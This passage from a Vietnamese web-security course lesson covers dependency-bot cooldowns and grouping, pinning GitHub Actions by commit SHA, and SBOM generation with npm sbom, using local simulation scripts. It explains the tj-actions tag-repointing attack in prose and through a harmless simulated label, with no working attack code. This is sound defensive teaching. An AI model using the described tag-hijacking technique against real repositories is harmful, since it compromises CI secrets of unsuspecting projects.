<div class="callout warn"><strong>Nguyên tắc đạo đức &amp; an toàn:</strong> Mọi mô phỏng trong bài chỉ chạy hoàn toàn cục bộ trên máy của bạn với siêu dữ liệu gói giả lập, thư mục tạm và không gửi bất kỳ yêu cầu nào ra kho công khai hay hệ thống không thuộc quyền sở hữu của bạn.</div>

<p>Hãy chạy <strong>Demo 1</strong> để thấy tận mắt sự khác biệt giữa cấu hình bot ngây thơ (cooldown 0 ngày, không gom nhóm) và cấu hình an toàn (cooldown 7 ngày, gom nhóm gói dev, ưu tiên bỏ qua cooldown cho bản vá bảo mật). Lưu ý hàm <code>Date.parse(chuoiISO)</code> trong JavaScript: nó đổi chuỗi thời gian ISO-8601 sang mili-giây tính từ năm 1970, giúp ta tính chính xác tuổi của từng bản phát hành theo giờ và ngày:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/01-cooldown-and-grouping.mjs</span>
<span class="tok-comment">// Mô phỏng bộ quyết định của Dependabot / Renovate: ngây thơ vs an toàn (cooldown + gom nhóm + ưu tiên CVE).</span>

const NOW_ISO = '2026-12-01T10:00:00Z';
const NOW_MS = Date.parse(NOW_ISO);
const HOUR_MS = 60 * 60 * 1000;
const DAY_MS = 24 * HOUR_MS;

const candidateUpdates = [
  {
    pkg: 'mini-logger',
    from: '2.4.0',
    to: '2.4.1',
    updateType: 'patch',
    group: 'runtime',
    publishedAt: new Date(NOW_MS - 4 * HOUR_MS).toISOString(), <span class="tok-comment">// mới đăng 4 giờ (cửa sổ rủi ro chiếm tài khoản!)</span>
    isSecurityFix: false,
    note: 'bản vá nghi ngờ vừa bị kẻ xấu đẩy sau khi phishing tài khoản maintainer',
  },
  {
    pkg: 'express',
    from: '4.21.1',
    to: '4.21.2',
    updateType: 'patch',
    group: 'runtime',
    publishedAt: new Date(NOW_MS - 6 * HOUR_MS).toISOString(), <span class="tok-comment">// mới đăng 6 giờ NHƯNG là bản vá CVE đã xác nhận</span>
    isSecurityFix: true,
    advisory: 'GHSA-demo-express-patch',
  },
  {
    pkg: 'eslint',
    from: '9.14.0',
    to: '9.15.0',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 10 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
  {
    pkg: '@typescript-eslint/parser',
    from: '8.14.0',
    to: '8.15.0',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 10 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
  {
    pkg: '@typescript-eslint/eslint-plugin',
    from: '8.14.0',
    to: '8.15.0',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 10 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
  {
    pkg: 'typescript',
    from: '5.6.3',
    to: '5.7.2',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 12 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
];

function evaluatePolicy(updates, { cooldownDays, groupDevTools }) {
  const prs = [];
  const held = [];
  const devBucket = [];

  for (const u of updates) {
    const ageHours = Math.round((NOW_MS - Date.parse(u.publishedAt)) / HOUR_MS);
    const ageDays = ageHours / 24;

    <span class="tok-comment">// Bản vá bảo mật (security update) luôn bỏ qua cooldown để vá CVE ngay lập tức</span>
    if (!u.isSecurityFix &amp;&amp; cooldownDays &gt; 0 &amp;&amp; ageDays &lt; cooldownDays) {
      held.push({
        pkg: &#96;&#36;{u.pkg} &#36;{u.from} -&gt; &#36;{u.to}&#96;,
        ageHours,
        reason: &#96;PENDING COOLDOWN (mới &#36;{ageHours}h &lt; ngưỡng &#36;{cooldownDays} ngày)&#96;,
      });
      continue;
    }

    if (groupDevTools &amp;&amp; u.group === 'dev-lint') {
      devBucket.push(&#96;&#36;{u.pkg}@&#36;{u.to}&#96;);
    } else {
      prs.push({
        title: u.isSecurityFix
          ? &#96;[SECURITY] Bump &#36;{u.pkg} &#36;{u.from} -&gt; &#36;{u.to} (&#36;{u.advisory})&#96;
          : &#96;Bump &#36;{u.pkg} &#36;{u.from} -&gt; &#36;{u.to}&#96;,
        ageHours,
        bypassedCooldown: u.isSecurityFix &amp;&amp; ageDays &lt; cooldownDays,
      });
    }
  }

  if (devBucket.length &gt; 0) {
    prs.push({
      title: &#96;[GROUP dev-lint] Bump &#36;{devBucket.length} gói (&#36;{devBucket.join(', ')})&#96;,
      ageHours: 240,
      bypassedCooldown: false,
    });
  }

  return { prs, held };
}

console.log('=== KỊCH BẢN A: Cấu hình NGÂY THƠ (cooldown=0 ngày, không gom nhóm) ===');
const naive = evaluatePolicy(candidateUpdates, { cooldownDays: 0, groupDevTools: false });
console.log(&#96;Tổng số PR mở ra: &#36;{naive.prs.length} | Bị giữ chờ cooldown: &#36;{naive.held.length}&#96;);
for (const pr of naive.prs) {
  console.log(&#96;  - MỞ PR: &#36;{pr.title} (tuổi bản phát hành: &#36;{pr.ageHours}h)&#96;);
}
console.log('=&gt; Rủi ro: mini-logger@2.4.1 mới đăng 4h đã thành PR (dễ dính auto-merge) + 4 PR lẻ gây ngộp (PR fatigue)!');

console.log('&#92;n=== KỊCH BẢN B: Cấu hình AN TOÀN (cooldown=7 ngày, gom nhóm dev-lint, ưu tiên security) ===');
const hardened = evaluatePolicy(candidateUpdates, { cooldownDays: 7, groupDevTools: true });
console.log(&#96;Tổng số PR mở ra: &#36;{hardened.prs.length} | Bị giữ chờ cooldown: &#36;{hardened.held.length}&#96;);
for (const pr of hardened.prs) {
  const tag = pr.bypassedCooldown ? ' [bỏ qua cooldown vì là security fix]' : '';
  console.log(&#96;  - MỞ PR: &#36;{pr.title}&#36;{tag}&#96;);
}
for (const h of hardened.held) {
  console.log(&#96;  - GIỮ LẠI: &#36;{h.pkg} =&gt; &#36;{h.reason}&#96;);
}
console.log('=&gt; Kết quả: Chặn bản mini-logger@2.4.1 mới 4h, vá ngay CVE express, gom 4 gói dev thành 1 PR gọn gàng.');</code></pre>
<div class="out">=== KỊCH BẢN A: Cấu hình NGÂY THƠ (cooldown=0 ngày, không gom nhóm) ===
Tổng số PR mở ra: 6 | Bị giữ chờ cooldown: 0
  - MỞ PR: Bump mini-logger 2.4.0 -&gt; 2.4.1 (tuổi bản phát hành: 4h)
  - MỞ PR: [SECURITY] Bump express 4.21.1 -&gt; 4.21.2 (GHSA-demo-express-patch) (tuổi bản phát hành: 6h)
  - MỞ PR: Bump eslint 9.14.0 -&gt; 9.15.0 (tuổi bản phát hành: 240h)
  - MỞ PR: Bump @typescript-eslint/parser 8.14.0 -&gt; 8.15.0 (tuổi bản phát hành: 240h)
  - MỞ PR: Bump @typescript-eslint/eslint-plugin 8.14.0 -&gt; 8.15.0 (tuổi bản phát hành: 240h)
  - MỞ PR: Bump typescript 5.6.3 -&gt; 5.7.2 (tuổi bản phát hành: 288h)
=&gt; Rủi ro: mini-logger@2.4.1 mới đăng 4h đã thành PR (dễ dính auto-merge) + 4 PR lẻ gây ngộp (PR fatigue)!

=== KỊCH BẢN B: Cấu hình AN TOÀN (cooldown=7 ngày, gom nhóm dev-lint, ưu tiên security) ===
Tổng số PR mở ra: 2 | Bị giữ chờ cooldown: 1
  - MỞ PR: [SECURITY] Bump express 4.21.1 -&gt; 4.21.2 (GHSA-demo-express-patch) [bỏ qua cooldown vì là security fix]
  - MỞ PR: [GROUP dev-lint] Bump 4 gói (eslint@9.15.0, @typescript-eslint/parser@8.15.0, @typescript-eslint/eslint-plugin@8.15.0, typescript@5.7.2)
  - GIỮ LẠI: mini-logger 2.4.0 -&gt; 2.4.1 =&gt; PENDING COOLDOWN (mới 4h &lt; ngưỡng 7 ngày)
=&gt; Kết quả: Chặn bản mini-logger@2.4.1 mới 4h, vá ngay CVE express, gom 4 gói dev thành 1 PR gọn gàng.</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — bật auto-merge (tự động gộp) mà KHÔNG có cooldown, hoặc bỏ mặc tình trạng ngộp PR (PR fatigue).</strong> Có hai sai lầm trái ngược đều làm hỏng tự động cập nhật. Thứ nhất, nếu bạn bật tự gộp ngay lập tức cho mọi bản patch với cooldown bằng 0, một gói bị chiếm tài khoản mới đăng 2 tiếng sẽ được bot tự cài, chạy test và đẩy thẳng lên production trước cả khi đội bảo mật npm kịp nhận báo cáo gỡ bỏ. Thứ hai, nếu không gom nhóm (<code>groups</code>) trên một dự án Next.js + Express thật, sáng thứ Hai Dependabot xả ra 15 PR lẻ tẻ; chỉ sau hai tuần cả nhóm sẽ tắt thông báo vì ngộp PR và bỏ sót đúng một PR vá CVE Critical nằm lẫn trong đống đó. Luôn kết hợp <strong>gom nhóm + lịch theo tuần + cooldown (7–14 ngày nếu bật auto-merge) + bộ test CI bắt buộc</strong>.</p></div>

<h3>3. Khoá cứng GitHub Actions bằng commit SHA (và để Dependabot/Renovate tự cập nhật)</h3>
<p>Nhiều lập trình viên nhớ khoá chặt <code>node_modules</code>, nhưng quên mất rằng mỗi dòng <code>uses: owner/action@v4</code> trong <code>.github/workflows/*.yml</code> <strong>cũng là một thư viện bên thứ ba</strong> — thậm chí còn nhạy cảm hơn vì nó chạy ngay trên máy CI nơi chứa khoá SSH deploy, tài khoản Docker, token npm và bí mật cloud (ôn lại <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Bài 7.3</a>; để học sâu hơn về tăng cứng toàn bộ pipeline CI/CD, hãy đọc thêm Chương 14 của khoá <a href="/courses/github-actions">GitHub Actions</a>).</p>
<p>Hãy tưởng tượng một Git tag như <code>@v45</code> giống như một <strong>tờ giấy nhớ (sticky note)</strong> dán ngoài bìa hồ sơ. Nhìn vào thì tưởng cố định, nên bạn đinh ninh <code>@v45</code> hôm nay vẫn là đoạn code sạch mình đã kiểm tháng trước. Sự thật là bất kỳ ai chiếm được quyền ghi vào kho đó đều có thể bóc tờ giấy nhớ <code>v45</code> khỏi tập hồ sơ sạch rồi dán sang một tập hồ sơ chứa mã độc — mà không cần sửa một chữ nào trong tệp workflow của bạn! Đó <em>chính xác</em> là điều đã xảy ra trong vụ <code>tj-actions/changed-files</code> tháng 3/2025 (<code>CVE-2025-30066</code> / <code>GHSA-mrrh-fwg8-r2c3</code>): kẻ tấn công dời các tag từ <code>v1</code> đến <code>v45.0.7</code> sang commit <code>0e58ed8</code>, khiến hàng loạt workflow đang chạy tự động đọc bộ nhớ runner và in bí mật ra log CI.</p>
<p>Ngược lại, <strong>mã commit SHA đầy đủ 40 ký tự hệ thập lục phân</strong> (ví dụ <code>11bd71901bbe5b1630ceea73d27597364c9af683</code>) là dấu vân tay mật mã của đúng nội dung commit và lịch sử cha của nó. Việc kẻ xấu dời tag không hề thay đổi nội dung mà mã SHA đó trỏ tới. Còn nỗi lo "SHA dài ngoằng sao nhớ nổi bản mấy và ai đi cập nhật tay"? Quá đơn giản: ghi chú tên bản bằng comment ngay phía sau (<code># v4.2.2</code>) và thêm mục <code>package-ecosystem: "github-actions"</code> vào <code>.github/dependabot.yml</code> (hoặc <code>helpers:pinGitHubActionDigests</code> trong Renovate): bot sẽ mở PR đổi SHA (kèm dòng comment) khi có bản phát hành mới. Bot chỉ biết bản đó <em>mới hơn</em>, không biết nó có <em>an toàn</em> hay không.</p>

<p>Chạy <strong>Demo 2</strong> để thấy tận mắt tag <code>@v45</code> bị dời sang mã độc trong khi SHA 40 ký tự vẫn đứng yên, đồng thời chạy bộ kiểm toán tự động rà hai tệp workflow trước/sau và <code>dependabot.yml</code>. Lưu ý biểu thức chính quy (regex) <code>/^[0-9a-f]{40}$/i</code>: dấu <code>^</code> và <code>$</code> khoá đầu và cuối chuỗi, <code>[0-9a-f]{40}</code> đòi đúng 40 ký tự thập lục phân (0–9 hoặc a–f), còn cờ <code>i</code> cho phép không phân biệt hoa thường:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/02-pin-actions-audit.mjs</span>
<span class="tok-comment">// Mô phỏng tấn công đổi đích Git tag (như vụ tj-actions/changed-files 03/2025, CVE-2025-30066)</span>
<span class="tok-comment">// và công cụ kiểm tra workflow GitHub Actions + dependabot.yml cục bộ.</span>

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const CLEAN_SHA = '11bd71901bbe5b1630ceea73d27597364c9af683';
const MALICIOUS_SHA = '0e58ed8671d6b60d0890c21b07f8835ace038e67';

const fakeActionRepo = {
  commits: {
    [CLEAN_SHA]: 'SAFE: liệt kê danh sách tệp thay đổi trong PR',
    [MALICIOUS_SHA]: 'MALICIOUS: đọc bộ nhớ runner, base64-encode bí mật và in ra log CI!',
  },
  tags: {
    v45: CLEAN_SHA, <span class="tok-comment">// Ban đầu tag v45 trỏ vào commit sạch</span>
  },
};

console.log('=== PHẦN 1: Vì sao Git tag @v45 nguy hiểm hơn commit SHA 40 ký tự ===');
console.log(&#96;[Trước tấn công] uses: vendor/changed-files@v45          -&gt; &#36;{fakeActionRepo.commits[fakeActionRepo.tags.v45]}&#96;);
console.log(&#96;[Trước tấn công] uses: vendor/changed-files@&#36;{CLEAN_SHA.slice(0, 12)}... -&gt; &#36;{fakeActionRepo.commits[CLEAN_SHA]}&#96;);

<span class="tok-comment">// Kẻ xấu chiếm quyền repo và dời tag v45 sang commit độc hại (không cần đổi số phiên bản!)</span>
fakeActionRepo.tags.v45 = MALICIOUS_SHA;
console.log('&#92;n[!] Kẻ tấn công chiếm token repo và dời tag v45 -&gt; commit độc hại...');
console.log(&#96;[Sau tấn công]   uses: vendor/changed-files@v45          -&gt; &#36;{fakeActionRepo.commits[fakeActionRepo.tags.v45]}&#96;);
console.log(&#96;[Sau tấn công]   uses: vendor/changed-files@&#36;{CLEAN_SHA.slice(0, 12)}... -&gt; &#36;{fakeActionRepo.commits[CLEAN_SHA]}&#96;);

<span class="tok-comment">// Bộ rà soát workflow YAML + dependabot.yml trong thư mục dự án tạm</span>
const sandbox = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-3-gha-'));
const wfDir = path.join(sandbox, '.github', 'workflows');
fs.mkdirSync(wfDir, { recursive: true });

const vulnerableWorkflow = &#96;name: CI
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
      - uses: tj-actions/changed-files@v45
      - run: npm ci --ignore-scripts &amp;&amp; npm test
&#96;;

const hardenedWorkflow = &#96;name: CI
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0
      - run: npm ci --ignore-scripts &amp;&amp; npm test
&#96;;

const dependabotYml = &#96;version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule: { interval: "weekly" }
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule: { interval: "weekly" }
&#96;;

fs.writeFileSync(path.join(wfDir, 'ci-before.yml'), vulnerableWorkflow);
fs.writeFileSync(path.join(wfDir, 'ci-after.yml'), hardenedWorkflow);
fs.writeFileSync(path.join(sandbox, '.github', 'dependabot.yml'), dependabotYml);

const FULL_SHA_RE = /^[0-9a-f]{40}$/i;

function auditWorkflow(filePath) {
  const lines = fs.readFileSync(filePath, 'utf8').split('&#92;n');
  const findings = [];
  for (let i = 0; i &lt; lines.length; i++) {
    const m = lines[i].match(/^&#92;s*-?&#92;s*uses:&#92;s*([^&#92;s#]+)/);
    if (!m) continue;
    const spec = m[1];
    if (spec.startsWith('./')) continue; <span class="tok-comment">// local action trong cùng repo</span>
    const atIdx = spec.lastIndexOf('@');
    const ref = atIdx &gt;= 0 ? spec.slice(atIdx + 1) : '';
    const pinned = FULL_SHA_RE.test(ref);
    findings.push({ line: i + 1, spec, pinned });
  }
  return findings;
}

console.log('&#92;n=== PHẦN 2: Kiểm toán tệp workflow GitHub Actions ===');
for (const name of ['ci-before.yml', 'ci-after.yml']) {
  const results = auditWorkflow(path.join(wfDir, name));
  const unpinned = results.filter((r) =&gt; !r.pinned);
  console.log(&#96;&#92;nTệp: .github/workflows/&#36;{name} (tổng &#36;{results.length} action, chưa ghim SHA: &#36;{unpinned.length})&#96;);
  for (const r of results) {
    const status = r.pinned ? 'OK (ghim SHA 40 ký tự)' : 'CANH BAO (tag khả biến!)';
    console.log(&#96;  dòng &#36;{r.line}: &#36;{r.spec} -&gt; &#36;{status}&#96;);
  }
}

const depText = fs.readFileSync(path.join(sandbox, '.github', 'dependabot.yml'), 'utf8');
const hasGhaUpdater = /package-ecosystem:&#92;s*["']?github-actions["']?/.test(depText);
console.log(&#96;&#92;nKiểm tra .github/dependabot.yml có cập nhật github-actions: &#36;{hasGhaUpdater ? 'CO (tự giữ SHA luôn mới)' : 'KHONG'}&#96;);

fs.rmSync(sandbox, { recursive: true, force: true });</code></pre>
<div class="out">=== PHẦN 1: Vì sao Git tag @v45 nguy hiểm hơn commit SHA 40 ký tự ===
[Trước tấn công] uses: vendor/changed-files@v45          -&gt; SAFE: liệt kê danh sách tệp thay đổi trong PR
[Trước tấn công] uses: vendor/changed-files@11bd71901bbe... -&gt; SAFE: liệt kê danh sách tệp thay đổi trong PR

[!] Kẻ tấn công chiếm token repo và dời tag v45 -&gt; commit độc hại...
[Sau tấn công]   uses: vendor/changed-files@v45          -&gt; MALICIOUS: đọc bộ nhớ runner, base64-encode bí mật và in ra log CI!
[Sau tấn công]   uses: vendor/changed-files@11bd71901bbe... -&gt; SAFE: liệt kê danh sách tệp thay đổi trong PR

=== PHẦN 2: Kiểm toán tệp workflow GitHub Actions ===

Tệp: .github/workflows/ci-before.yml (tổng 3 action, chưa ghim SHA: 3)
  dòng 7: actions/checkout@v4 -&gt; CANH BAO (tag khả biến!)
  dòng 8: actions/setup-node@v4 -&gt; CANH BAO (tag khả biến!)
  dòng 9: tj-actions/changed-files@v45 -&gt; CANH BAO (tag khả biến!)

Tệp: .github/workflows/ci-after.yml (tổng 2 action, chưa ghim SHA: 0)
  dòng 9: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 -&gt; OK (ghim SHA 40 ký tự)
  dòng 10: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 -&gt; OK (ghim SHA 40 ký tự)

Kiểm tra .github/dependabot.yml có cập nhật github-actions: CO (tự giữ SHA luôn mới)</div>

<p>Để ý thêm một chi tiết bảo mật nhỏ nhưng cực đáng giá trong <code>ci-after.yml</code>: dòng <code>permissions: contents: read</code>. Dòng này ép <code>GITHUB_TOKEN</code> mặc định xuống quyền tối thiểu (chỉ đọc mã nguồn), nên kể cả một bước CI gặp trục trặc cũng không thể tự push commit hay ghi đè bản release. Để học trọn vẹn các lớp bảo mật CI/CD — xác thực cloud qua OIDC, kiểm soát kết nối ra ngoài của runner và mẫu phân quyền workflow — bạn xem tiếp Chương 14 của khoá <a href="/courses/github-actions">GitHub Actions</a> và khoá <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>.</p>
<div class="callout warn"><p><strong>Ghim SHA <em>không</em> che được những gì:</strong></p>
<ul>
<li><strong>SHA độc thì vẫn độc.</strong> Bạn tự ghim vào nó, hoặc bot nâng bạn lên đúng nó, là bạn chạy mã độc.</li>
<li><strong>Phần bên trong không bị khoá.</strong> Action có thể gọi một action con bằng tag, hoặc tải script hay tệp thực thi về lúc chạy; SHA của bạn không đóng băng hai thứ đó.</li>
</ul>
<p>Vì vậy: đọc diff của mọi PR đổi SHA, giữ <code>cooldown</code> cho <code>github-actions</code>, và kiểm SHA đó thuộc đúng repo gốc chứ không phải commit từ một fork. GitHub có thể hiển thị commit của fork ngay dưới địa chỉ của repo gốc; trang đó có dòng cảnh báo commit không thuộc nhánh nào của repo này. Hãy đối chiếu SHA với tag phát hành, ví dụ bằng <code>git ls-remote https://github.com/actions/checkout "refs/tags/v4.2.2*"</code>.</p>
<p><strong>Đánh đổi: action ghim bằng SHA không có Dependabot alerts.</strong> Dependabot alerts chỉ cảnh báo cho action tham chiếu theo phiên bản semver (như <code>@v4.2.2</code>), không cảnh báo cho action ghim SHA. <em>Version updates</em> vẫn nâng được SHA, nhưng đó là nâng cấp định kỳ, không phải cảnh báo lỗ hổng. Bù lại, hãy theo dõi advisory của các action bạn dùng (GitHub Advisory Database) hoặc chạy <code>zizmor</code>, audit <code>known-vulnerable-actions</code> của nó sẽ tra giúp (cần mạng và một GitHub token).</p></div>

<h3>4. SBOM là gì? Nhãn thành phần dinh dưỡng của phần mềm</h3>
<p>Cầm bất kỳ gói mì hay chai nước nào ở cửa hàng tiện lợi và lật mặt sau lên: bạn luôn thấy một <strong>bảng thành phần</strong> in chuẩn hoá. Nếu cơ quan an toàn thực phẩm thu hồi một lô chất bảo quản bị lỗi, siêu thị không cần mang từng hộp bánh đi xét nghiệm hoá học — họ chỉ việc soi bảng thành phần và rút đúng các sản phẩm bị dính chỉ trong vài phút. <strong>SBOM (Software Bill of Materials — Bảng kê thành phần phần mềm)</strong> chính là nhãn thành phần đọc được bằng máy dành cho mỗi bản build phần mềm: một tệp JSON hoặc XML chuẩn liệt kê mọi thư viện trực tiếp lẫn bắc cầu, đúng phiên bản, giấy phép (license), mã băm toàn vẹn và quan hệ gói nào kéo gói nào.</p>
<p><strong>Khoan — sao <code>package-lock.json</code> chưa phải là SBOM?</strong> Câu hỏi cực kỳ xác đáng! <code>package-lock.json</code> là định dạng riêng của npm, chỉ mô tả các gói JavaScript. Một hệ thống thật ở công ty có API Node.js, frontend Next.js, dịch vụ Spring Boot (Java), worker Python và cả các gói hệ điều hành Linux bên trong container Docker. Công cụ quét lỗ hổng và đội ứng phó sự cố cần <em>một</em> định dạng thống nhất xuyên suốt mọi ngôn ngữ. Hai chuẩn quốc tế đang dẫn đầu hiện nay là:</p>

<table>
<thead>
<tr>
<th>Đặc điểm</th>
<th>CycloneDX</th>
<th>SPDX</th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>Tổ chức &amp; chuẩn quốc tế</strong></td>
<td>Tổ chức OWASP (chuẩn hoá quốc tế <strong>ECMA-424</strong>).</td>
<td>Linux Foundation (SPDX 2.2.1 được công nhận là <strong>ISO/IEC 5962:2021</strong>; 2.3 và 3.0 là các bản phát hành sau, 3.0 bổ sung các hồ sơ mô-đun).</td>
</tr>
<tr>
<td><strong>Thế mạnh gốc</strong></td>
<td>Bảo mật ứng dụng (AppSec), đồ thị phụ thuộc, theo dõi lỗ hổng và hỗ trợ gốc <strong>VEX</strong>.</td>
<td>Tuân thủ giấy phép mã nguồn mở và pháp lý (từ SPDX 3.0 mở rộng mạnh sang bảo mật &amp; AI).</td>
</tr>
<tr>
<td><strong>Công cụ phổ biến</strong></td>
<td><code>npm sbom --sbom-format cyclonedx</code>, plugin CycloneDX tích hợp sẵn của Spring Boot 3.3+, OWASP Dependency-Track, Syft, Trivy.</td>
<td><code>npm sbom --sbom-format spdx</code>, nút "Export SBOM" trên GitHub Dependency Graph, Syft, Trivy.</td>
</tr>
<tr>
<td><strong>Nên chọn chuẩn nào?</strong></td>
<td>Lựa chọn mặc định cho đội kỹ thuật &amp; bảo mật ứng dụng (Node.js + Spring Boot).</td>
<td>Dùng khi bộ phận mua sắm/pháp lý yêu cầu rõ SPDX (lưu ý: ISO/IEC 5962:2021 là bản 2.2.1, còn <code>npm sbom</code> sinh bản 2.3).</td>
</tr>
</tbody>
</table>

<p>Ở cả CycloneDX lẫn SPDX, mỗi thành phần đều có mã định danh duy nhất gọi là <strong>PURL (Package URL — địa chỉ định danh gói thống nhất, chuẩn ECMA-427)</strong> theo cú pháp <code>pkg:&lt;loại&gt;/&lt;không-gian-tên&gt;/&lt;tên&gt;@&lt;phiên-bản&gt;</code>:</p>
<ul>
<li>Gói npm thường: <code>pkg:npm/express@4.21.2</code></li>
<li>Gói npm có scope (ký tự <code>@</code> mã hoá thành <code>%40</code>): <code>pkg:npm/%40types/node@22.10.0</code></li>
<li>Thư viện Maven / Spring Boot: <code>pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1</code></li>
<li>Gói hệ điều hành Alpine trong ảnh Docker: <code>pkg:apk/alpine/openssl@3.3.2-r0</code></li>
</ul>
<p>Tin vui cho người dùng Node.js: từ npm v10 trở lên đã tích hợp sẵn lệnh <code>npm sbom</code>, bạn không cần cài thêm bất kỳ công cụ ngoài nào để sinh SBOM đúng chuẩn! Chạy <strong>Demo 3</strong> để gọi thẳng lệnh <code>npm sbom --package-lock-only</code> ngoại tuyến trên dự án giả lập <code>labflow-api</code> và đối chiếu bản CycloneDX 1.5 (dùng <code>--omit=dev</code> để chỉ lấy gói chạy production) với bản SPDX-2.3 (đủ cả gói dev). Lưu ý biểu thức <code>process.platform === 'win32' ? 'npm.cmd' : 'npm'</code>: trên Windows, lệnh npm chạy qua tệp vỏ <code>npm.cmd</code>, kiểm tra <code>process.platform</code> giúp cùng một script chạy mượt trên cả macOS, Linux và Windows:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/03-generate-sbom.mjs</span>
<span class="tok-comment">// Sinh SBOM thật chuẩn CycloneDX 1.5 và SPDX 2.3 hoàn toàn ngoại tuyến bằng npm sbom --package-lock-only</span>
<span class="tok-comment">// trên một dự án LabFlow API giả lập trong thư mục tạm.</span>

import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

function fakeSri(label) {
  const b64 = crypto.createHash('sha512').update(label).digest('base64');
  return &#96;sha512-&#36;{b64}&#96;;
}

const projectDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-3-sbom-'));

fs.writeFileSync(
  path.join(projectDir, 'package.json'),
  JSON.stringify(
    {
      name: 'labflow-api',
      version: '1.4.0',
      license: 'MIT',
      dependencies: {
        express: '^4.21.2',
        'mini-merge': '1.2.1',
      },
      devDependencies: {
        eslint: '^9.15.0',
      },
    },
    null,
    2
  )
);

fs.writeFileSync(
  path.join(projectDir, 'package-lock.json'),
  JSON.stringify(
    {
      name: 'labflow-api',
      version: '1.4.0',
      lockfileVersion: 3,
      requires: true,
      packages: {
        '': {
          name: 'labflow-api',
          version: '1.4.0',
          license: 'MIT',
          dependencies: { express: '^4.21.2', 'mini-merge': '1.2.1' },
          devDependencies: { eslint: '^9.15.0' },
        },
        'node_modules/express': {
          version: '4.21.2',
          resolved: 'https://registry.npmjs.org/express/-/express-4.21.2.tgz',
          integrity: fakeSri('express-4.21.2-demo-tarball'),
          license: 'MIT',
          dependencies: { 'body-parser': '1.20.3', qs: '6.13.0' },
        },
        'node_modules/body-parser': {
          version: '1.20.3',
          resolved: 'https://registry.npmjs.org/body-parser/-/body-parser-1.20.3.tgz',
          integrity: fakeSri('body-parser-1.20.3-demo-tarball'),
          license: 'MIT',
        },
        'node_modules/qs': {
          version: '6.13.0',
          resolved: 'https://registry.npmjs.org/qs/-/qs-6.13.0.tgz',
          integrity: fakeSri('qs-6.13.0-demo-tarball'),
          license: 'BSD-3-Clause',
        },
        'node_modules/mini-merge': {
          version: '1.2.1',
          resolved: 'https://registry.npmjs.org/mini-merge/-/mini-merge-1.2.1.tgz',
          integrity: fakeSri('mini-merge-1.2.1-demo-tarball'),
          license: 'MIT',
        },
        'node_modules/eslint': {
          version: '9.15.0',
          dev: true,
          resolved: 'https://registry.npmjs.org/eslint/-/eslint-9.15.0.tgz',
          integrity: fakeSri('eslint-9.15.0-demo-tarball'),
          license: 'MIT',
        },
      },
    },
    null,
    2
  )
);

const npmBin = process.platform === 'win32' ? 'npm.cmd' : 'npm';
const execOpts = { cwd: projectDir, encoding: 'utf8', shell: process.platform === 'win32' };

<span class="tok-comment">// 1. Sinh CycloneDX chỉ gồm gói production (--omit=dev)</span>
const cdxRaw = execFileSync(
  npmBin,
  ['sbom', '--package-lock-only', '--sbom-format', 'cyclonedx', '--sbom-type', 'application', '--omit=dev'],
  execOpts
);
const cdx = JSON.parse(cdxRaw);

console.log('=== SBOM CycloneDX (chỉ production: --omit=dev) ===');
console.log(&#96;Định dạng: &#36;{cdx.bomFormat} &#36;{cdx.specVersion} | Công cụ sinh: &#36;{cdx.metadata.tools[0].vendor} &#36;{cdx.metadata.tools[0].name}&#96;);
console.log(&#96;Gốc dự án: &#36;{cdx.metadata.component.purl}&#96;);
console.log(&#96;Số thành phần production: &#36;{cdx.components.length} (eslint thuộc devDependencies đã bị loại bỏ)&#96;);
for (const c of cdx.components) {
  const hash = c.hashes?.[0];
  const lic = c.licenses?.[0]?.license?.id || 'UNKNOWN';
  console.log(&#96;  - &#36;{c.purl} | license=&#36;{lic} | &#36;{hash.alg}=&#36;{hash.content.slice(0, 16)}...&#96;);
}
console.log('&#92;nCây phụ thuộc (dependencies graph trong CycloneDX):');
for (const d of cdx.dependencies) {
  if (d.dependsOn.length &gt; 0) {
    console.log(&#96;  &#36;{d.ref} -&gt; [&#36;{d.dependsOn.join(', ')}]&#96;);
  }
}

<span class="tok-comment">// 2. Sinh SPDX (bao gồm cả devDependencies để so sánh)</span>
const spdxRaw = execFileSync(
  npmBin,
  ['sbom', '--package-lock-only', '--sbom-format', 'spdx'],
  execOpts
);
const spdx = JSON.parse(spdxRaw);
const hasEslintInSpdx = spdx.packages.some((p) =&gt; p.name === 'eslint');
console.log('&#92;n=== So sánh với SBOM SPDX (đủ cả devDependencies) ===');
console.log(&#96;Định dạng: &#36;{spdx.spdxVersion} | Tổng packages (gồm cả gốc + dev): &#36;{spdx.packages.length} | Có eslint: &#36;{hasEslintInSpdx}&#96;);

fs.rmSync(projectDir, { recursive: true, force: true });</code></pre>
<div class="out">=== SBOM CycloneDX (chỉ production: --omit=dev) ===
